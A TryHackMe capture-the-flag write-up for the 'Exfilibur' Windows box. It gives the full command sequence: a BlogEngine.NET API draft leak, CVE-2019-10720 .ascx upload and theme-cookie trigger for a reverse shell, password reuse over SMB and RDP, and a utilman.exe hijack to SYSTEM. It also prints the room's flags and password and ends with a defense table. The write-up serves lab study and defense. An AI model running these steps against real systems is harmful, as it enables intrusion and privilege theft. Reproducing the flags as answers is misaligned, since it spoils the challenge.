---
tags:
  - CTF
  - TryHackMe
  - writeup
  - blogengine
  - cve-2019-10720
  - idor
  - password-reuse
  - utilman-hijack
  - windows-privesc
  - acl-abuse
  - dotnet
difficulty: Hard
platform: TryHackMe
date: 2026-04-28
status: Pwned ✅
flags:
  user: THM{HACKERS_EXFILTRATE_DATA_NOT_DRAGONS}
  root: THM{STOP_ABUSING_PRIVILEGES_IN_CAMELOT}
---

# Exfilibur — TryHackMe

## Summary

Exfilibur is a Windows Server 2019 box running BlogEngine.NET 3.3.7.0 on IIS. The unauthenticated `/api/pages` endpoint leaks unpublished drafts, one of which contains the admin password `Excal1burP@ss1337` along with a hint that "the password was not supposed to be reused" — pure foreshadowing for the lateral move later. Authenticated as the BlogEngine admin, an `Editor` role can upload an `.ascx` file via `/api/upload?action=file` and trigger it for RCE via the `theme` cookie traversal (CVE-2019-10720), landing a reverse shell as `merlin`. Merlin's PowerShell history contained `runas /user:kingarthy powershell`, hinting at credential reuse — the same Excalibur password authenticated as the local user `kingarthy` via SMB. Final privilege escalation to SYSTEM exploited a misconfigured ACL on `C:\Windows\System32\utilman.exe` that allowed kingarthy to take ownership and replace the binary with `cmd.exe`, then trigger it as SYSTEM via the Ease of Access button on the RDP login screen.

---

## Flags

| Flag | Value |
|------|-------|
| User flag | `THM{HACKERS_EXFILTRATE_DATA_NOT_DRAGONS}` |
| Root flag | `THM{STOP_ABUSING_PRIVILEGES_IN_CAMELOT}` |

---

## Enumeration

```bash
# /etc/hosts entry
echo "<IP> exfilibur.thm" | sudo tee -a /etc/hosts

# Full TCP port scan
nmap --privileged -Pn -sV -sC -p- --min-rate 5000 <IP>
# 80/tcp   open  http          Microsoft HTTPAPI httpd 2.0
# 3389/tcp open  ms-wbt-server Microsoft Terminal Services
# Hostname: EXFILIBUR
# OS: Windows Server 2019 (build 17763)
```

Root web returns 403. Directory enumeration with feroxbuster against `raft-medium-directories.txt` discovers `/blog/` containing a BlogEngine.NET installation:

```bash
feroxbuster -u http://<IP> \
  -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt \
  -x aspx,asp,html,txt,bak,config -t 50
```

Version fingerprinting via the RSS generator tag confirms the exact target version:

```bash
curl -s http://<IP>/blog/post/welcome | grep -i generator
# <generator>BlogEngine.NET 3.3.7.0</generator>
```

> [!tip]
> **BlogEngine.NET version fingerprinting.** The `<generator>` tag in any RSS/syndication feed leaks the exact version. Also visible in `/blog/Custom/themes/blog/syndication.axd`, `/blog/rsd.axd`, and the page footer. Always grab the version before pivoting to exploits — 3.3.6 vs 3.3.7 vs 3.3.8 each have different attack chains.

---

## Step 1 — IDOR on `/api/pages` Reveals Unpublished Draft with Password

BlogEngine.NET 3.3.7's REST endpoints have inconsistent auth checks. The `/api/users` endpoint requires authentication, but `/api/posts` and `/api/pages` are accessible unauthenticated and return ALL items including drafts marked `IsPublished: false`.

```bash
curl -s "http://<IP>/blog/api/pages" | python3 -m json.tool
```

The fifth entry was a draft titled `"Decoding Camelot: Unveiling King Arthur's Secret Word"` with `IsPublished: false`. Fetching the draft directly by GUID:

```bash
curl -s "http://<IP>/blog/api/pages/18f1dea7-43fd-4853-87e4-9080584faa14" | python3 -m json.tool
```

Returns the full draft content including:

> *"...an administrator's account safeguarded by the password: 'Excal1burP@ss1337'. **This password was not supposed to be reused.**"*

The password reuse line was the room author hand-feeding the lateral path for later.

> [!important]
> **`IsPublished: false` doesn't mean inaccessible.** BlogEngine stores drafts and trash items in the same XML store as published content. Index endpoints leak GUIDs that allow direct retrieval of items the index itself shouldn't list. This is a textbook IDOR pattern worth checking on any CMS — the index is a feature, the leak is the bug.

---

## Step 2 — Authentication and Foothold via CVE-2019-10720

Login to BlogEngine admin at `/blog/Account/login.aspx` with `admin / Excal1burP@ss1337`. The admin user has the `Editor` role (not full admin), which restricts which exploitation primitives are available.

### Upload Phase

CVE-2019-10719 (`dirPath` traversal) requires admin role and returns 401 for editors. CVE-2019-10720 (theme cookie traversal) only needs file upload permission, which editors have via `/api/upload?action=file`:

```bash
COOKIE=".ASPXAUTH=<value>"
TARGET="http://<IP>"

# Upload PostView.ascx as a "file" - lands in dated subdirectory under App_Data/files
curl -s -b "$COOKIE" \
  "$TARGET/blog/api/upload?action=file" \
  -F "file=@PostView.ascx;filename=PostView.ascx"
# Response: "/blog/file.axd?file=%2f2026%2f04%2fPostView.ascx|PostView.ascx (1.9KB)"
```

The `PostView.ascx` payload is the classic Aaron Bishop reverse shell — a control that opens a TCP socket on load and redirects cmd.exe through it.

### Trigger Phase

The `theme` cookie value is read by `BlogSettings.Theme` on every page render. Setting it to a relative path traversing into `App_Data/files/2026/04` causes BlogEngine to load and compile `PostView.ascx` from there as part of any post render:

```bash
# Listener
rlwrap nc -lvnp 4444

# Trigger - hangs because PostView.ascx never returns (it's running our shell)
timeout 30 curl -s -b "$COOKIE; theme=../../App_Data/files/2026/04" \
  "$TARGET/blog/post/welcome" -o /dev/null -w "HTTP %{http_code}\n"
```

The hang IS the success signal — `OnLoad()` enters an infinite TCP read loop, so the request never completes. Listener catches a shell as `exfilibur\merlin` (BlogEngine runs under DefaultAppPool, configured to impersonate merlin).

> [!warning]
> **The Aaron Bishop `PostView.ascx` payload is x86-only by default.** If you build your own with a different reverse shell stub, ensure you don't import `System.Management.Automation` or other namespaces that may not be in BlogEngine's compilation context — you'll get a 500 error with no obvious diagnostic and waste 20 minutes wondering why nothing fires. Stick to the canonical payload until you have a shell, then upgrade.

---

## Step 3 — Initial Recon as merlin

```cmd
whoami
:: exfilibur\merlin

whoami /priv
:: SeChangeNotifyPrivilege       Enabled
:: SeImpersonatePrivilege         Enabled    <-- normally road to SYSTEM via Potato
:: SeIncreaseWorkingSetPrivilege  Disabled

dir C:\Users
:: Administrator (Admin)
:: kingarthy     (user flag target)
:: merlin        (us)
```

`SeImpersonatePrivilege` is enabled, suggesting Potato attacks are the intended path. Multiple Potato variants (PrintSpoofer64, GodPotato, SharpEfsPotato) were attempted but Defender's signature scanner ate every public binary. Architecture mismatches (the SharpEfsPotato precompiled binary was x86 while default PowerShell is x64) added an additional debugging layer.

> [!note]
> **Potato variants were a red herring on this room.** The room is themed around exfiltration ("Exfilibur"), not token impersonation. Defender being aggressive was deliberate misdirection — the room author wanted us off the Potato path. The actual escalation primitive was a misconfigured ACL on a system binary, not a privilege abuse.

### The pivot signal — merlin's PowerShell history

```cmd
type "C:\Users\merlin\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"
```

Output:

```
Get-Date
Get-Process
runas /user:kingarthy powershell
Get-WmiObject Win32_ComputerSystem
Get-ChildItem $env:USERPROFILE\Documents
Get-WmiObject -Class Win32_Product
Get-HotFix
```

Combined with the draft page's "password not supposed to be reused" hint, the path was clear: try `Excal1burP@ss1337` for kingarthy.

---

## Step 4 — Lateral merlin → kingarthy via Password Reuse

`runas` requires interactive context and won't work over the reverse shell. Validate the credential via SMB instead:

```cmd
net use \\localhost\IPC$ /user:kingarthy "Excal1burP@ss1337" && echo SUCCESS_KINGARTHY || echo FAIL_KINGARTHY
:: SUCCESS_KINGARTHY

net use \\localhost\IPC$ /user:Administrator "Excal1burP@ss1337" && echo SUCCESS_ADMIN || echo FAIL_ADMIN
:: FAIL_ADMIN  (Administrator has a different password - that's the root challenge)
```

Group enumeration confirmed kingarthy is in `Remote Desktop Users`:

```cmd
net localgroup "Remote Desktop Users"
:: kingarthy

net localgroup Administrators
:: Administrator    (only)
```

RDP in as kingarthy:

```bash
xfreerdp /u:kingarthy /p:'Excal1burP@ss1337' /v:<IP> /cert:ignore /dynamic-resolution
```

User flag retrieved from desktop:

```cmd
type C:\Users\kingarthy\Desktop\user.txt
:: THM{HACKERS_EXFILTRATE_DATA_NOT_DRAGONS}
```

> [!tip]
> **`net use \\<host>\IPC$` is the cleanest credential validator on Windows.** Unlike trying to map C$ (admin-only) or running runas (interactive-only), IPC$ accepts any valid credential and returns immediately. Use `&& echo SUCCESS || echo FAIL` to make the result unambiguous when the reverse shell echoes inconsistently.

---

## Step 5 — Privilege Escalation to SYSTEM via utilman.exe ACL Abuse

kingarthy isn't in the local Administrators group, so standard escalation primitives shouldn't work. However, kingarthy had effective ownership/modify rights on `C:\Windows\System32\utilman.exe`:

```powershell
takeown /f $env:windir\system32\utilman.exe
:: SUCCESS: The file (or folder): "C:\Windows\system32\utilman.exe" now owned by user "EXFILIBUR\kingarthy".

icacls $env:windir\system32\utilman.exe /grant "$($env:username):F"
:: processed file: C:\Windows\system32\utilman.exe
:: Successfully processed 1 files; Failed processing 0 files
```

The `takeown` succeeding for a non-admin user is the actual root vulnerability — the room had a misconfigured ACL on this specific system binary that granted kingarthy enough rights to claim ownership.

### The Sticky Keys / utilman Hijack

`utilman.exe` is launched as **SYSTEM** when a user clicks the Ease of Access icon on the Windows login/lock screen. Replace it with `cmd.exe`:

```powershell
Copy-Item $env:windir\system32\cmd.exe $env:windir\system32\utilman.exe -Force
```

### Trigger as SYSTEM

1. From kingarthy session: `logoff` (terminates the session)
2. Reconnect via xfreerdp — Windows lock screen appears
3. Click the **Ease of Access** icon (wheelchair, bottom-left of login screen)
4. A black `cmd.exe` window pops as `nt authority\system`

```cmd
whoami
:: nt authority\system

type c:\Users\Administrator\Desktop\root.txt
:: The system cannot find the file specified.

type c:\Users\Administrator\Desktop\root.txt.txt
:: THM{STOP_ABUSING_PRIVILEGES_IN_CAMELOT}
```

> [!note]
> **Root flag was `root.txt.txt`** — Windows Save dialog auto-appended `.txt` when the room author saved it. Common CTF authoring quirk. If `type root.txt` fails, try `dir` to list the actual filename before assuming the file is missing.

---

## Attack Chain Summary

```
Port 80 IIS → /blog/ BlogEngine.NET 3.3.7.0 fingerprint
   → /api/pages unauthenticated IDOR → unpublished draft leaks admin creds
       → Login as admin (Editor role)
           → /api/upload?action=file uploads PostView.ascx to App_Data/files/YYYY/MM
               → CVE-2019-10720: theme cookie traversal triggers RCE
                   → Reverse shell as exfilibur\merlin (DefaultAppPool impersonating merlin)
                       → PSReadLine history hints at runas /user:kingarthy
                           → Password reuse: Excal1burP@ss1337 works for kingarthy via SMB
                               → RDP as kingarthy → user flag
                                   → Misconfigured ACL: takeown utilman.exe succeeds as non-admin
                                       → Replace utilman.exe with cmd.exe
                                           → Logoff, reconnect, click Ease of Access
                                               → SYSTEM cmd.exe → root flag
```

---

## Key Concepts

**IDOR via List Endpoints in CMS REST APIs.** When a CMS exposes `/api/{collection}` for listing and `/api/{collection}/{id}` for retrieval, authentication checks are often inconsistent between the two. The list endpoint may filter `IsPublished: true` for display logic but return all GUIDs. Once you have a GUID, the retrieval endpoint may have weaker auth (or none). Always test both list and individual-fetch endpoints unauthenticated, and check the response for items that shouldn't be visible (drafts, trashed, hidden, scheduled future-publish). This pattern affects BlogEngine.NET, older WordPress REST API configurations, and many self-hosted CMS platforms.

**CVE-2019-10720 — Theme Cookie Path Traversal.** BlogEngine reads the `theme` cookie on every page render via `BlogSettings.Theme`. The value is concatenated into a path used to load `PostView.ascx`. By setting `theme=../../App_Data/files/YYYY/MM`, an attacker can redirect that path to a directory they control via the standard file upload functionality. The .ascx is then compiled and executed by ASP.NET as part of the page render, yielding RCE in the IIS AppPool context. Distinct from CVE-2019-10719 (`dirPath` traversal in the upload itself) — the theme cookie path requires only file upload, not directory traversal during upload, so it's exploitable by lower-privileged BlogEngine roles like Editor.

**Editor vs Admin Role Gating in BlogEngine.NET.** BlogEngine has fine-grained role permissions — Editor users can upload files via `/api/upload?action=file` (lands in dated subdirectory) but NOT via `?action=filemgr&dirPath=...` (admin-only). Many public exploit PoCs assume admin role and use the dirPath variant. When that returns 401, switch to action=file and use the theme cookie trigger instead. The 3.3.7 patch for CVE-2019-6714 added auth checks to the dirPath variant but missed the theme cookie path entirely, which is why 10720 still works on patched 3.3.6 → 3.3.7.

**utilman.exe / Sticky Keys Hijack.** Windows accessibility binaries (`utilman.exe`, `sethc.exe`, `osk.exe`, `narrator.exe`, `magnify.exe`) launch as SYSTEM when triggered from the login/lock screen because the SYSTEM user owns the desktop at that point. Replacing any of these binaries with `cmd.exe` and triggering them via the Ease of Access button or 5x Shift sequence yields a SYSTEM shell pre-authentication. The hijack requires Modify rights on the binary — which is normally restricted to TrustedInstaller. When ACLs are misconfigured (CTF rooms, hardening mistakes, third-party software setting overly-permissive ACLs on Windows directories), this becomes exploitable by non-admin users.

**ACL Misconfiguration as a Privilege Escalation Primitive.** Most Windows priv-esc material focuses on token abuse (SeImpersonate → Potato), DLL hijacking, or service binary modification. A frequently-overlooked vector is direct file ACLs on system binaries — when `icacls C:\Windows\System32\<binary>.exe` shows a non-default principal (any user/group besides TrustedInstaller, SYSTEM, Administrators) with M, F, or W rights, that's a path to whatever runs that binary. PowerUp's `Find-PathDLLHijack` and `Find-ProcessDLLHijack` look at PATH-based hijacks but don't check ACLs on bin paths themselves. Always include `accesschk.exe -uwq C:\Windows\System32\` (or `Get-Acl` enumeration) in Windows priv-esc playbooks.

---

## Detection / Defense

| Control | What it Prevents |
|---|---|
| BlogEngine.NET upgrade to 3.3.8.0+ | CVE-2019-10719 / CVE-2019-10720 (theme cookie + dirPath traversal RCE) |
| Web.config `<location path="api/pages">` with `<authorization><deny users="?"/>` | Unauthenticated draft leak via `/api/pages` |
| IIS application pool isolation (don't impersonate domain users) | RCE landing as a real user instead of `IIS APPPOOL\*` |
| Disable `runas` history retention via PSReadLine `Set-PSReadLineOption -HistorySaveStyle SaveNothing` for sensitive accounts | Credential leak via PowerShell history |
| Audit ACLs on `C:\Windows\System32\*.exe` for non-default principals | utilman / sticky-keys hijack via misconfigured ACL |
| Group Policy: "Network Access: Do not allow storage of passwords and credentials for network authentication" | Cached credential reuse |
| BlogEngine role review (no Editor unless needed; restrict file upload) | Authenticated RCE chain via low-privilege user |
| File integrity monitoring on `C:\Windows\System32\utilman.exe`, `sethc.exe`, `osk.exe` | Detection of accessibility binary hijacks |

---

## Dead Ends

| Approach | Why It Failed |
|---|---|
| Default credentials (`admin/admin`, `admin/password`) for BlogEngine login | Custom password set, intentional CTF design |
| `dirPath` traversal upload (CVE-2019-10719) | Editor role lacks permission, returned 401 |
| PrintSpoofer64.exe via `certutil` | Defender real-time protection deleted on write |
| GodPotato-NET4.exe | Same — Defender signature kill |
| SharpEfsPotato.exe in-memory load via `[Reflection.Assembly]::Load()` | Architecture mismatch (precompiled binary was x86, default PowerShell is x64) |
| 32-bit PowerShell (SysWOW64) in-memory load | Hung silently, no diagnostic — likely AMSI killed before invoke |
| AMSI bypass via `[Ref].Assembly` reflection | Cmd shell terminal mangled `$b.Name` to `$[b.Name](http://b.Name)` (URL auto-linking), broke syntax |
| AWS IMDS for credentials | Box is on EC2 but no IAM role attached / IMDS not reachable from kingarthy session — red herring from "Exfilibur" naming |
| Right-click "Run as Administrator" in kingarthy session | Just elevated kingarthy's own token — kingarthy isn't actually in Administrators group |

---

## Tools

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `feroxbuster` | Directory brute force, BlogEngine path discovery |
| `curl` | API endpoint testing, IDOR exploitation, exploit triggering |
| `python3 -m http.server` | Hosting payloads for target download |
| `python3 -m json.tool` | Parsing BlogEngine API JSON responses |
| `nc` / `rlwrap` | Reverse shell listener |
| `xfreerdp` | RDP client for kingarthy interactive session |
| `certutil` | Native Windows binary downloader (built-in LOLBin) |
| BlogEngine `PostView.ascx` payload | CVE-2019-10720 exploitation control |
| `takeown` / `icacls` | Windows ownership and ACL manipulation for utilman hijack |
| `net use` | SMB credential validation against IPC$ |

---

## Lessons Learned

1. **Always check API list endpoints unauthenticated, and probe individual GUIDs from those listings even if the index appears benign.** The `/api/pages` IDOR was the entire room's foothold. Tools like ffuf and feroxbuster don't recursively pull JSON-listed GUIDs by default — that's a manual step worth scripting into your default CMS workflow.

2. **Don't fight Defender on a CTF for more than 10 minutes — pivot to enumeration.** I burned significant time chaining PrintSpoofer → GodPotato → SharpEfsPotato → in-memory loads → AMSI bypasses → source compilation, all of which were Defender vs binary signatures. The room's actual escalation path was a misconfigured ACL discoverable in one `icacls` command. When binaries keep getting eaten, the room author probably designed the room around a different primitive.

3. **PowerShell command history (`PSReadLine\ConsoleHost_history.txt`) is the highest-ROI Windows enumeration target.** Admins paste credentials into commands constantly (`net user X P /add`, `runas /user:X powershell`, `Invoke-Command -Credential`) and PSReadLine writes those to disk by default with no rotation. This is the Windows equivalent of `~/.bash_history` and should be the first file you read after `whoami /priv`.

4. **Room theme is a hint but can also be misdirection.** "Exfilibur" + welcome post hammering "data exfiltration" + AWS SDK preinstalled + EC2 hosting all pointed at an AWS metadata exfil path. The actual room used utilman.exe ACL abuse. Read the theme as a clue but verify with enumeration; don't tunnel-vision on the most obvious thematic interpretation.

5. **`takeown /f` succeeding when you don't expect it IS the vulnerability.** Standard Windows auditing assumes only TrustedInstaller and Administrators can take ownership of system32 binaries. When a non-admin user can run `takeown` on `utilman.exe` successfully, that's not a feature — that's the misconfiguration that makes the entire box exploitable. Notice the success and follow it.

---

*TryHackMe — Exfilibur | Pwned*
